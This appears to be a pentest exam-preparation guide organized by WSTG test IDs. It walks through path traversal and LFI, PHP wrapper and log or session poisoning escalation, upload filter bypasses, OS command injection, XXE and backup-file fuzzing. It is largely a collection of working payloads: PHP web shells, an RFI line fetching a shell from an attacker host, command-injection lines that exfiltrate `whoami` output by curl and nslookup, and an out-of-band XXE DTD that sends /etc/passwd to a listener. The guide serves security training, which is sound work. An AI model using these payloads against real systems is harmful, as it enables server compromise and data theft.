# Phase 4 – WSTG File and Resource Attacks: Walkthrough + Guide

**Tags:** `ASYNC` start at once, keep working while it runs · `MANUAL` Burp Repeater/curl, no automation replaces it · `EXTRA` only when a question or a blocker points to it. Every block keeps its WSTG ID.

**Colour code (on every step heading):** <span style="background:#b7e4c7;color:#000">&nbsp;🟩 Green = mandatory&nbsp;</span> run it on every entry point recon found, or as soon as the fact that triggers it appears (a branch, queued without waiting). <span style="background:#fff9b0;color:#000">&nbsp;🟨 Light yellow = optional&nbsp;</span> run it only when a question points to it, as a fallback, or if time allows. The emoji squares keep the code visible in viewers that ignore background colours.

**How to use it:** *Study* by reading the context lines and **Watch** notes. *Execute* by jumping to the payload and reading only the **Read** line. Blocks A–K follow the order you work in. Inside each block, core payloads come first and the ones with a *When* line are triggered extras. Every block ends with a **Next** column. It is a pointer, not a gate: the stages in the *Summary* set the sequence, and a branch (upload, command injection, XXE) is queued when its trigger shows, without waiting for it. **If it fails** points to a section of [📜 cheatsheet.md](<./📜 cheatsheet.md>). Worked, step-by-step examples for every technique live in [🧪 LABS/FileAttacks.md](<./🧪 LABS/FileAttacks.md>) — read the matching lab when a payload here does not click. The question lookup, the discovery map and troubleshooting are at the end.

***

## Summary

**Goal.** Turn every file-handling entry point Phase 1 recon found — a parameter that names a path, an upload form, an import/export feature, an XML/SOAP/SVG/office-document consumer, anything that shells out to the OS — into a confirmed read, write or execution primitive, then answer the *exact* data point a question asks for: a file's contents, a command's output, a stolen value, a shell. This phase attacks entry points Phase 1 already mapped; it does not go looking for new ones.

**Ground rules (they apply to every stage).**
- **The question is a scenario, not an invitation to exploit everything.** A download parameter plus "what is the third line of `/etc/passwd`" needs one targeted read, not a full LFI-to-RCE chain. Read what is actually being asked before escalating.
- **Detection before escalation, always.** Never spend a wrapper, an upload bypass, or an OOB XXE payload before the basic probe (block B) has confirmed the entry point actually behaves the way you expect. Guessing the technique first is the most common way to waste the clock on a dead parameter.
- **The OS and backend decide the payload, not the vulnerability class.** `../` climbs on Linux, `..\` (or both) on Windows; `php://` wrappers only exist on a PHP backend; a log-poisoning path depends on the web server and distro. Fingerprint (block C) before writing an escalation payload.
- **This phase is nine WSTG IDs wide, not one.** Unlike SQLi's single `WSTG-INPV-05`, expect several of `WSTG-ATHZ-01`, `WSTG-INPV-07`, `WSTG-INPV-11`, `WSTG-INPV-12`, `WSTG-CONF-03`, `WSTG-CONF-04`, `WSTG-CONF-09`, `WSTG-BUSL-08` and `WSTG-BUSL-09` to be tested independently, often on different endpoints of the same target — do not assume one confirmed technique rules out the others.
- **Manual confirms, automation extracts.** A human proves the primitive exists with a handful of requests; ffuf and commix do the repetitive work of enumerating backups, extensions and blind command output. The single biggest time sink in this phase is hand-building a character-by-character blind command extraction — commix does the same work in one command.
- **Time-box every candidate.** Detection and fingerprinting cost a handful of requests each; give them a few minutes. If a technique resists both the simple and the bypassed payload, move to the next entry point — a parameter that resists all of blocks B, D, E, F and G is not the one the question is about.
- **A Kali reset wipes everything.** Copy confirmed payloads, saved shells, saved request files and tool output to the host PC as you go, same as every other phase.

**Three ideas hold the process together.**
- **Detection before escalation.** The traversal/LFI probe (block B) and the upload/command/XML probes (blocks E, F, G) are each a gate for their own technique — a clean response that never differs is not a lead, it is a dead end to drop and move past.
- **OS and backend decide the payload family.** A wrapper that only exists on PHP, a log path that only exists on a given distro, or a separator that only exists on a given shell, all fail silently on the wrong target — fingerprint (block C) before committing to one.
- **Manual confirms, automation extracts.** Proving a parameter traverses, a form uploads, or a field reaches the OS shell is worth doing by hand because it is fast and it is what later questions assume you already know. Enumerating every backup filename or every blind command character by hand is not — hand that to ffuf or commix (block I) the moment the primitive is confirmed.

**Restart rule.** Every new entry point this phase itself turns up — a parameter inside a referenced JS file, a hidden upload form, an XML-consuming endpoint only visible after login, a file revealed by block H's enumeration — re-enters the process at block B (or the matching detection block for its type).

**Root checks.** What every candidate entry point gets, in this order: type it (file/path parameter, upload form, command-shelling feature, XML consumer) → run its matching detection block → fingerprint OS/backend if it confirms → escalate with the matching block → automate the repetitive part → close out (blocks B–K). Skipping the fingerprint step is the single biggest cause of a wrapper or log path that "should have worked" on the wrong stack.

**The process in eight stages.** Each one says why it exists, what it hands to the next, and which block holds its payloads.

**Stage 0 · Prepare (block A).** Pull the entry-point list straight from Phase 1: every file/path parameter, upload form, import/export feature, and any endpoint accepting XML/SOAP/SVG/office documents. Decide the saved-request convention now, before you need it under time pressure — a saved request turns a confirmed finding into a one-line commix/ffuf run instead of a re-typed one.

**Stage 1 · Detect traversal/LFI (block B; `WSTG-ATHZ-01` starts here).** Send a traversal payload to every candidate path parameter and read the diff: a rendered file's real content, a changed status, or nothing at all. This is the cheapest test in the phase and the gate that decides whether blocks C and D are worth running on this parameter.

**Stage 2 · Fingerprint (block C).** For every confirmed candidate, name the OS and the backend language from Phase 1's whatweb/header output or from which traversal variant worked. This is the step most people skip, and the one that decides whether block D's wrapper payload, or block H's sensitive-file guess, has any chance of firing.

**Stage 3 · Escalate a read into execution (block D).** On a PHP backend, a confirmed LFI escalates to source disclosure (`php://filter`) and then to code execution (log/session poisoning, or remote wrappers if `allow_url_include` is on) — in that order of risk and reliability.

**Stage 4 · Upload, command and XML channels (blocks E, F, G).** Independently of traversal, test every upload form (store, then confirm execution, then bypass the weakest filter layer), every feature that visibly shells out (separator, then timing if blind), and every XML/SOAP/SVG/office-document consumer (classic entity read, then SSRF/XInclude/blind OOB if nothing reflects). These three run in parallel with each other, not after one another.

**Stage 5 · Enumerate the cheap wins (block H).** Backup suffixes, leftover version-control folders and extension-handling checks need no injection at all — they are single requests or a short fuzz, and they often answer a question outright or hand block D a file to read.

**Stage 6 · Automate (block I).** A confirmed command injection, handed to commix, does in one command what a manual blind extraction would cost an hour of the clock. A confirmed entry point for backups/extensions, handed to ffuf, enumerates faster and more completely than a manual guess list.

**Stage 7 · Close out (block K).** One completeness pass per target, not one per finding. Copy every saved request file, shell and tool transcript to the host PC, because a Kali reset erases `recon/`.

**Where things run (this phase needs about the same channels as Phase 3).**
- **Burp Repeater, the main channel:** every traversal/upload/command/XML probe and every escalation payload. One tab per candidate entry point, renamed `<ENTRY>-<TYPE>`.
- **A terminal:** commix and ffuf, one instance at a time, routed through Burp with `--proxy=http://127.0.0.1:8080`/`-x http://127.0.0.1:8080` so the run lands in the same HTTP history as everything else. `curl`/`exiftool` for one-off wrapper, log-poisoning and polyglot construction.
- **The browser (same proxy):** only to confirm an uploaded shell executes, or to read a rendered file a scenario asks you to view visually.

**Three questions to ask after every result.** (1) *Did the response actually change, and how* — real file content, execution output, a reflected entity value, or only timing? (2) *Which technique does that change support* — a read primitive to escalate (block D), an upload to bypass further (block E), a shell to extract from (block F), or an XML channel to pivot (block G)? (3) *Do I already have the value the question asked for*, or does one more targeted step get it?

**What this phase is not.** It is not recon — Phase 1 already found the parameters, forms and upload points; an entry point this phase never probes is an entry point never tested, so go back to Phase 1 block J if the inventory looks thin. It is not SQLi or XSS, even when the same parameter is also vulnerable to one of those — note the lead and keep this phase to its own WSTG IDs. Subdomain takeover (`WSTG-CONF-11`, sometimes mapped to this folder) belongs to Phase 1's vhost/DNS discovery, not here. Insecure deserialization (block J) is tested only when a concrete symptom (a `phar://` wrapper, a visible serialized blob) points to it, never by default on every target.

**Four foundational techniques.** Every block below is one of them.

| Technique | What it is | Tools | Blocks |
|---|---|---|---|
| Path/OS diffing | A traversal payload sent, then the response (real file content, status, size) compared to a clean baseline | curl, Burp Repeater | B, C |
| Read-to-execution escalation | Turning a confirmed file-read primitive into source disclosure or code execution via a wrapper, log/session poisoning, or a bypassed upload | Burp Repeater, curl, exiftool | D, E |
| Shell/XML channel confirmation | A separator or an XML entity sent, then the response (output, timing, reflected value, parser error) read for a working channel | Burp Repeater, curl | F, G |
| Automated enumeration | Handing a confirmed command injection to commix, or a confirmed entry point to ffuf, so repetitive extraction/discovery runs in one pass instead of by hand | commix, ffuf | H, I |

**What depends on what.** This is why the stage order above is fixed, not arbitrary.

| Step | Needs | Produces |
|---|---|---|
| Traversal probe | The Phase 1 entry-point list | A confirmed path parameter, and how deep it traverses |
| OS/backend fingerprint | A confirmed candidate, or Phase 1's whatweb output | The OS family and backend language, which decide every later payload |
| LFI escalation | A fingerprinted PHP backend | Source disclosure, then a code-execution primitive |
| Upload confirmation | An in-scope upload form | A storage path, and whether it executes code as stored |
| Upload bypass | A confirmed non-executing upload | A working filter bypass, then a confirmed shell |
| Command injection probe | A feature that shells out | An in-band or blind execution channel |
| XXE probe | An XML/SOAP/SVG/office-document consumer | An in-band read, or a blind/OOB channel |
| Backup/extension enumeration | A base path or filename pattern | A leftover file, or a confirmed executable extension |
| commix/ffuf run | A confirmed injection point or entry point | Extracted command output, or an enumerated file list |

***

## Conventions

| Placeholder | Meaning |
|---|---|
| `<URL>` | The page or endpoint under test |
| `<PARAM>` | The parameter, field, filename or header being tested |
| `<FILE>` | The target file path, OS-appropriate |
| `<N>` | A traversal depth (number of `../` segments) |
| `<OS>` | The fingerprinted OS family: `linux` or `windows` |
| `<WEBROOT>` | The application's base directory, once known |
| `<CMD>` | The OS command to run |
| `<ATTACKER>` | A listener address reachable from the target (same-subnet on exam day, not a public service) |
| `<REQ_FILE>` | A saved raw HTTP request, `recon/req-<name>.txt`, built for `commix -r` |
| `<SCHEME>` / `<VHOST>` / `<PORT>` | Same meaning as Phase 1 |
| `<COOKIE>` / `<PROXY>` | `PHPSESSID=...` / `127.0.0.1:8080`, same as Phase 1 |

**The traversal probe (every candidate path parameter gets this before anything else):**
```text
../../../etc/passwd
../../../../../../etc/passwd
..\..\..\windows\win.ini
```
Send increasing depth until the file renders or the response stops changing; the depth that works is `<N>`. A string-context parameter needs no special handling beyond the path itself; a parameter that only accepts a filename (not a path) may still be injectable via the `filename` field of a multipart upload (block E).

**What the response did, and what it means**

| Response | Context | Do |
|---|---|---|
| A real file's content renders (`root:x:0:0...`, `[fonts]`) | Traversal/LFI confirmed, OS identified by which payload worked | Block C, then D |
| Status/size changes but no file content renders | Candidate, inconclusive on its own | Try an encoded/double-encoded/non-recursive variant before dropping it |
| Identical response for every depth and every variant | Not reflected here, or fully sanitised | Drop this parameter, try the next entry point |
| An uploaded file is stored and reachable | Upload channel confirmed | Confirm execution (block E) before calling it a finding |
| A command separator changes output or timing | Command/code injection candidate | Block F |
| An XML entity's value is reflected, or a parser error names the file | XXE in-band channel | Block G |
| `403`, a rewritten request, or a generic block page | A filter or WAF is in front | Phase 1 block M, then Phase 8 (encoding bypass) |

- **Burp scope and setup:** identical to Phase 1 (see [startup checklist](<../00-Exam-Setup-and-Proxies/startup-checklist.md>)). This phase lives mostly in Repeater: one tab per candidate, renamed `<ENTRY>-<TYPE>`, plus the browser for confirming an uploaded shell's execution.
- **Saving a request for commix/ffuf:** the moment a candidate confirms, open it in Repeater's **Raw** tab, Ctrl+A, Ctrl+C, then paste into a text editor (`mousepad recon/req-<name>.txt &`) and save. One file per confirmed entry point, named after the parameter — do this immediately, not after moving to the next candidate.
- **Encoding:** `../` is rarely encoded by default; add `%2e%2e%2f`/`%252e%252e%252f`/`....//` only when the plain sequence is filtered. A multipart upload's `filename` field and an XML body's entity value are sent as-is, not URL-encoded, since they are not query-string values.
- **Baseline before you diff.** `curl -sk -o /tmp/base.html -w "%{http_code} %{size_download}\n" "<SCHEME>://<VHOST>/<URL>?<PARAM>=legit.txt"` once, then compare every later response's size and status against it — the same calibration idea as Phase 1's ffuf baseline, applied to one request instead of a wordlist.
- **OS/backend quick-reference** (full table in the cheatsheet):

| OS / stack | Path separator | Confirms via | Escalation available |
|---|---|---|---|
| Linux | `/`, `../` | `/etc/passwd` renders | Wrappers, log/session poisoning (PHP), native shell separators |
| Windows | `\`, `..\` (often `/` too) | `win.ini` renders | IIS `web.config`, `cmd.exe` separators, no `php://` wrappers unless PHP is installed |
| PHP backend (either OS) | — | Error text, `.php` extension, `X-Powered-By` | `php://` wrappers, log/session poisoning, `.htaccess` upload bypass |

- **Step format:** heading with tags, context line, payload block, **Read** quote, optional **Watch** note, table (save flag, next action). Extra blocks add a *When* line. Main blocks add **If it fails**.

***

## A. Setup & entry-point inventory

#### <span style="background:#b7e4c7;color:#000">&nbsp;Pull the worklist from Phase 1&nbsp;</span>

Two minutes, before any payload. This phase attacks entry points Phase 1 already found — it does not go looking for new ones.

```bash
mkdir -p recon
grep -rohE '"(file|page|template|doc|path|include|dir|load|download)"' recon/ 2>/dev/null | sort -u
grep -rohE '<input[^>]*type="file"[^>]*>' recon/ 2>/dev/null
```

> **Read:** Your worklist is every parameter that names a file/path, every upload form, every import/export feature from Phase 1 block J, and any endpoint whose `Content-Type` is `application/xml`, `text/xml`, `image/svg+xml`, or an office MIME type.
> **Watch:** Prioritise by the scenario. If the question names a download link or a profile-picture upload, start there — do not sweep every parameter in the inventory before touching the one the question is actually about.

| Save to file | Next |
|:---:|---|
| `[ ]` | Decide the saved-request convention, then detect traversal (block B). |

#### <span style="background:#b7e4c7;color:#000">&nbsp;Save a request, before you need it&nbsp;</span>

```bash
mousepad recon/req-<NAME>.txt &
```

> **Read:** A saved raw request turns a confirmed finding into a one-line `commix -r`/`ffuf` run (block I) instead of a request re-typed from memory under time pressure.
> **Watch:** Do this the moment a candidate confirms in block B, E, F or G — Burp Community cannot save a project, so copy/paste from Repeater's Raw tab is the only path, and it is one less thing to redo after a reset.

| Save to file | Next |
|:---:|---|
| `[x]` | Detect every entry point (block B, and E/F/G in parallel). |

***

## B. Detect — path traversal and LFI

#### <span style="background:#b7e4c7;color:#000">&nbsp;Traversal probe on every path parameter&nbsp;</span> · `WSTG-ATHZ-01` · `MANUAL`

The single most important step for this technique. Nothing in blocks C–D runs until this confirms a read.

```bash
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=../../../etc/passwd"
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=..%2f..%2f..%2fetc%2fpasswd"
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=....%2f%2f....%2f%2f....%2f%2fetc%2fpasswd"
```

> **Read:** A rendered file's real content (`root:x:0:0...`) confirms traversal, not just a changed status or size. Match the output against the *What the response did, and what it means* table in Conventions.
> **Watch:** If the plain sequence does nothing, try the encoded, double-encoded, and non-recursive variants before dropping the parameter — a filter that strips `../` once, or decodes only once, leaves a working sequence behind in each case respectively.

| Save to file | Next |
|:---:|---|
| `[ ]` | Renders → fingerprint OS/backend (block C). Nothing at all → try a Windows-style payload once, then drop this parameter. |

**If it fails →** cheatsheet: *Detection probe variants*, *Path traversal payload bank*.

***

## C. Fingerprint OS and backend

#### <span style="background:#b7e4c7;color:#000">&nbsp;Name the OS and the backend language&nbsp;</span> · `WSTG-ATHZ-01`

Run once per confirmed candidate, before writing any escalation payload.

```bash
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=../../../../../../etc/passwd"
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=..\\..\\..\\windows\\win.ini"
```

> **Read:** Whichever payload rendered a file names the OS; Phase 1's whatweb/header output (`X-Powered-By`, `.php` extensions, error text) names the backend language. Match both against the *OS/backend quick-reference* table in Conventions — this decides every payload in block D, and which sensitive files are worth guessing in block H.
> **Watch:** A Linux target can still run a non-PHP backend (Java, Python, Node) — in that case block D's wrappers do not apply; escalate instead through block F (command injection) or block E (upload) if either is also in scope.

| Save to file | Next |
|:---:|---|
| `[ ]` | PHP backend confirmed → LFI escalation (block D). Non-PHP backend → treat this as a read-only finding unless block E or F also confirms. |

**If it fails →** cheatsheet: *Sensitive file path reference*.

***

## D. LFI escalation (PHP)

#### <span style="background:#b7e4c7;color:#000">&nbsp;Source disclosure via `php://filter`, try first&nbsp;</span> · `WSTG-ATHZ-01`

```text
<PARAM>=php://filter/convert.base64-encode/resource=<FILE>
```

> **Read:** The response carries the target file's **source**, base64-encoded — decode locally (`base64 -d`) to read PHP code instead of its rendered output. Works without `allow_url_fopen`/`allow_url_include`, so it is the lowest-risk, highest-success escalation to try first.
> **Watch:** This is read-only; it never gives code execution by itself. Use it to read the application's own source (looking for hardcoded credentials, included files, or further LFI sinks) before attempting execution below.

| Save to file | Next |
|:---:|---|
| `[ ]` | Source read → note any credentials/paths found, continue below if execution is the question. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Code execution via log poisoning&nbsp;</span> · `WSTG-ATHZ-01`

*When:* the question needs a shell or command output, not just a file read, and a web server access log is reachable at the confirmed traversal depth.

```text
User-Agent: <?php system($_GET['cmd']); ?>
```

```text
<PARAM>=../../../../../../var/log/apache2/access.log&cmd=id
<PARAM>=../../../../../../var/log/nginx/access.log&cmd=id
```

> **Read:** The injected `User-Agent` is stored verbatim in the access log; including that log through the confirmed LFI executes it as PHP, and `cmd` becomes your shell parameter.
> **Watch:** Log paths vary by distro and web server — if the first guess 404s, adjust the path and retry at the confirmed depth before assuming poisoning does not apply. A failed log-poisoning attempt does not disprove the underlying LFI.

| Save to file | Next |
|:---:|---|
| `[ ]` | `id` output renders → shell confirmed, note it as the finding or pivot to answer the question. Log path not found → session poisoning below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Code execution via session poisoning&nbsp;</span> · `WSTG-ATHZ-01`

*When:* log poisoning's path is not reachable, but the app issues a predictable session file.

```text
Set this session value (e.g. a search box, a preference field) to: <?php system($_GET['cmd']); ?>
```

```text
<PARAM>=../../../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id
```

> **Read:** The session file stores the injected value under the session's predictable path; including it through LFI runs it the same way as a poisoned log.
> **Watch:** The session storage path differs by distro/configuration (`/var/lib/php/sessions/`, `/tmp/`) — confirm with a harmless traversal read of the directory first if directory listing is possible, or try both common paths.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → same as log poisoning, above. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Remote/data wrappers&nbsp;</span> · `WSTG-ATHZ-01`

*When:* log and session poisoning are both unreachable. Requires `allow_url_include=On`, disabled by default since PHP 5.2 — confirm plausibility (an old or deliberately misconfigured stack) before spending time here.

```text
<PARAM>=php://input                                     (POST body becomes the included code)
<PARAM>=data://text/plain;base64,<BASE64_PHP_PAYLOAD>
<PARAM>=http://<ATTACKER>/shell.txt                      (classic RFI)
```

> **Read:** `php://input` executes the raw POST body as PHP; `data://` executes an inline base64-encoded payload; a classic RFI fetches and executes a file from `<ATTACKER>`.
> **Watch:** A failure here most often means `allow_url_include=Off` (the modern default), not a broken payload — do not retry endlessly; fall back to log/session poisoning or another block entirely.

| Save to file | Next |
|:---:|---|
| `[x]` | Shell confirmed → read the exact value the scenario asked for. Copy the working payload and any extracted output to the host PC before a reset. |

**If it fails →** cheatsheet: *PHP wrapper reference*, *Log and session poisoning cookbook*.

***

## E. File upload attacks

#### <span style="background:#b7e4c7;color:#000">&nbsp;Store, locate, confirm execution&nbsp;</span> · `WSTG-BUSL-08` · `WSTG-BUSL-09`

*When:* an upload form is in scope. This is the same detect-then-escalate shape as block B, applied to a stored file instead of a read.

```text
1. Upload a legitimate file (e.g. a real .jpg).
2. Note the storage path from the response or a predictable naming convention.
3. Request the stored file directly.
```

> **Read:** If the legitimate file is reachable, the upload channel exists. The real question is whether that location **executes** code — upload a minimal web shell next and request it with its own parameter (`?cmd=id`).
> **Watch:** A `200` on the stored file alone is not a finding — confirm actual command output, not just that the file is reachable.

| Save to file | Next |
|:---:|---|
| `[ ]` | Shell executes as uploaded → done, note the finding. Rejected or served as static/plain text → bypass the layer actually in place, below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Bypass the weakest filter layer&nbsp;</span> · `WSTG-BUSL-08` · `WSTG-BUSL-09`

*When:* the plain upload was rejected or stored without executing. Try in this order — cheapest bypass first.

```text
Content-Type: application/x-php  →  image/jpeg                     (Content-Type bypass)
shell.php.jpg / shell.pHp / shell.phtml / shell.php5 / shell.phar   (extension bypass / alternate executable extensions)
shell.php%00.jpg                                                    (legacy null byte, pre-5.3.4 PHP)
shell.php.  /  shell.php%20  /  shell.asp;.jpg                      (trailing dot/space, IIS semicolon trick)
```

> **Read:** Each line defeats one specific validation layer — swap the `Content-Type` header if the server trusts it blindly; try an alternate extension the server still executes if only a blacklist is in place; try the trailing/null-byte tricks only against an older or IIS-flavoured stack.
> **Watch:** Confirm which layer is actually failing (block H's extension-handling check tells you which extensions execute) before guessing blindly — a bypass for the wrong layer wastes a request without new information.

| Save to file | Next |
|:---:|---|
| `[ ]` | Executes → done. Still blocked → directory escape or `.htaccess`, below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Escape an execution-blocked directory&nbsp;</span> · `WSTG-BUSL-08`

*When:* the upload directory itself disables script execution regardless of extension.

```text
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"
```

> **Read:** A path-traversal sequence inside the `filename` field can land the stored file outside the execution-blocked directory, into one that is not.
> **Watch:** This only works when the server does not re-sanitise the filename before writing it — a `404` on the expected escaped path means it does.

| Save to file | Next |
|:---:|---|
| `[ ]` | Lands outside the blocked directory and executes → done. No effect → `.htaccess` bypass, below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;`.htaccess` extension override&nbsp;</span> · `WSTG-BUSL-08` · `EXTRA`

*When:* arbitrary filenames are accepted and the server is Apache.

```apacheconf
AddType application/x-httpd-php .jpg
```

> **Read:** Uploading this as `.htaccess` registers `.jpg` as executable PHP for that directory — every subsequent "image" upload under that extension now runs as code.
> **Watch:** Only works if `.htaccess` overrides are allowed (`AllowOverride` is not `None`) and the filename `.htaccess` itself is accepted by the upload filter.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → re-upload the shell under the now-executable extension. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Magic-byte and polyglot bypass&nbsp;</span> · `WSTG-BUSL-09` · `EXTRA`

*When:* content/magic-byte inspection is active on top of extension filtering.

```text
GIF89a;<?php system($_GET['cmd']); ?>
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```

> **Read:** A valid magic-byte header, or a payload hidden in EXIF metadata of an otherwise-valid image, satisfies content inspection while the extension bypass (above) still gets it executed.
> **Watch:** This defeats *content* checks only — it still needs a working extension bypass from above to actually run as PHP.

| Save to file | Next |
|:---:|---|
| `[x]` | Shell executes → read the exact value the scenario asked for. Copy the shell and output to the host PC before a reset. |

**If it fails →** cheatsheet: *File upload bypass bank*.

***

## F. OS and code command injection

#### <span style="background:#b7e4c7;color:#000">&nbsp;Separator probe on a shelling-out feature&nbsp;</span> · `WSTG-INPV-12` · `MANUAL`

*When:* a feature visibly calls the OS (a ping/diagnostic tool, an image-conversion or report-generation feature, an archive-extraction feature).

```text
; id
| id
|| id
&& id
`id`
$(id)
```

> **Read:** Command output (`uid=...`) rendering directly in the response confirms in-band OS command injection.
> **Watch:** Different shells accept different separators — `cmd.exe` (Windows) ignores backticks and `$()`; try `&`/`&&`/`|` there instead.

| Save to file | Next |
|:---:|---|
| `[ ]` | Output renders → extract directly, done. No visible change → timing confirmation below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Blind confirmation via timing&nbsp;</span> · `WSTG-INPV-12`

*When:* a separator causes no visible output change.

```text
; ping -c 10 127.0.0.1    Linux
& ping -n 10 127.0.0.1    Windows
```

```bash
curl -sk -o /dev/null -w "%{time_total}\n" "<SCHEME>://<VHOST>/<URL>?<PARAM>=; ping -c 10 127.0.0.1"
```

> **Read:** A ~10 second response time against a sub-second baseline confirms blind execution.
> **Watch:** Confirm the OS first (block C) — a `ping` flag from the wrong OS (`-c` on Windows, `-n` on Linux) silently fails and gives a false negative.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → commix (block I), or extract below if a reachable output channel exists. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Blind extraction without timing&nbsp;</span> · `WSTG-INPV-12` · `EXTRA`

*When:* timing is confirmed but the question needs an actual value, not just a yes/no.

```text
; curl http://<ATTACKER>/$(whoami)
; nslookup $(whoami).<ATTACKER>
; ping -c 10 127.0.0.1 && cat /etc/passwd > /var/www/static/out.txt
```

> **Read:** Redirecting output to a web-reachable static path, or exfiltrating via an outbound request to a listener, surfaces the value without needing in-band rendering.
> **Watch:** Kali has no internet on exam day — `<ATTACKER>` must be a same-subnet listener, not a public service; confirm reachability before relying on this.

| Save to file | Next |
|:---:|---|
| `[x]` | Value retrieved → read the exact answer the scenario asked for. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Code injection (distinct sink)&nbsp;</span> · `WSTG-INPV-11` · `EXTRA`

*When:* the sink is the application's own interpreter, not a shell — PHP `eval()`, Python `eval()`/`pickle.loads()`, Node `vm`.

```text
;phpinfo();
__import__('os').system('id')
```

> **Read:** A language-native payload, not a shell separator, is what confirms this sink — `WSTG-INPV-11` is a separate WSTG ID from `WSTG-INPV-12` and needs separate confirmation even on the same parameter.
> **Watch:** Confirm which sink actually applies (error text, framework/language from Phase 1) before choosing a payload family — a shell separator does nothing against a pure `eval()` sink and vice versa.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → same extraction options as OS command injection, above. |

**If it fails →** cheatsheet: *OS command injection payload bank*, *Code injection payload bank*.

***

## G. XXE

#### <span style="background:#b7e4c7;color:#000">&nbsp;Classic in-band file read&nbsp;</span> · `WSTG-INPV-07` · `MANUAL`

*When:* an endpoint accepts raw XML, SOAP, SVG, or an office-document format (zip archive of XML parts).

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>
```

> **Read:** The entity's value is reflected wherever the original field's value used to render — read the file content straight out of the response.
> **Watch:** A forced parser error that names the file path is still a positive signal even without a clean readout; a generic `500` is not.

| Save to file | Next |
|:---:|---|
| `[ ]` | Value reflected or error names the file → done, or pivot to SSRF below for a different question. Nothing reflects → blind/OOB variant below. |

#### <span style="background:#fff9b0;color:#000">&nbsp;SSRF via the same entity&nbsp;</span> · `WSTG-INPV-07` · `EXTRA`

*When:* the question targets internal network access rather than a file.

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://<INTERNAL_HOST>/"> ]>
```

> **Read:** Replacing the `SYSTEM` target with an internal URL instead of a file path turns the same primitive into an SSRF probe — the response (or its timing/error) confirms whether the internal host responded.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → note the reachable internal host/port as the finding. |

#### <span style="background:#fff9b0;color:#000">&nbsp;XInclude, when only a value is controlled&nbsp;</span> · `WSTG-INPV-07` · `EXTRA`

*When:* only a single field's value is attacker-controlled, not the whole `DOCTYPE`.

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

> **Read:** `XInclude` performs a similar file-read without needing a full external entity declaration — useful when the application builds the rest of the XML document itself.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → same readout as the classic case, above. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Blind/OOB via parameter entities&nbsp;</span> · `WSTG-INPV-07` · `EXTRA`

*When:* nothing reflects in-band and the simple `SYSTEM` entity produces no visible difference at all.

```xml
<!-- evil.dtd, hosted on a listener reachable from the target -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
%eval;
%exfil;
```

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<ATTACKER>/evil.dtd"> %xxe; ]>
```

> **Read:** The target fetches the external DTD, resolves the file into a parameter entity, and sends it back to the listener in a follow-up request — check the listener's log for the exfiltrated value.
> **Watch:** Kali has no internet on exam day — `<ATTACKER>` must be a same-subnet listener, not a public collaborator-style service; confirm reachability before relying on this technique.

| Save to file | Next |
|:---:|---|
| `[x]` | Value appears in the listener's log → read the exact answer the scenario asked for. |

#### <span style="background:#fff9b0;color:#000">&nbsp;Non-raw-XML carriers&nbsp;</span> · `WSTG-INPV-07` · `EXTRA`

*When:* the only reachable input is an uploaded SVG or office document, not a raw XML body.

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

> **Read:** The same entity techniques apply inside an SVG upload (rendered as an image) or a DOCX/XLSX/PPTX file (a zip archive — edit an inner `.xml` part, re-zip, upload) if the parser underneath resolves external entities.

| Save to file | Next |
|:---:|---|
| `[ ]` | Confirmed → same readout options as above, through whichever rendering path the app exposes (image render, document preview, export). |

**If it fails →** cheatsheet: *XXE payload bank*.

***

## H. Backup, unreferenced files and extension handling

#### <span style="background:#b7e4c7;color:#000">&nbsp;Fuzz backups and extensions&nbsp;</span> · `WSTG-CONF-03` · `WSTG-CONF-04` · `ASYNC`

No injection needed — this is pure enumeration, and it often hands blocks D/E a file to read or a fact to reuse.

```bash
ffuf -u "http://<VHOST>/<PATH>FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-extensions.txt -mc 200
ffuf -u "http://<VHOST>/FUZZ" -w <(for f in $(cat recon/files.txt); do for s in .bak .old .orig .zip .tar.gz .swp '~' .save; do echo "$f$s"; done; done) -mc 200
```

> **Read:** A `200` on a backup suffix or an alternate extension discloses source code, credentials or configuration outright — no exploitation step needed afterwards.
> **Watch:** Also check manually for `.git/`, `.svn/`, `.DS_Store`, `.env`, `config.php.bak`, `web.config.bak`, `wp-config.php~` — the highest-yield, lowest-effort candidates, worth a direct request before a full fuzz.

| Save to file | Next |
|:---:|---|
| `[ ]` | A backup/leftover found → read it directly, or through block B/D if it sits outside the web root. |

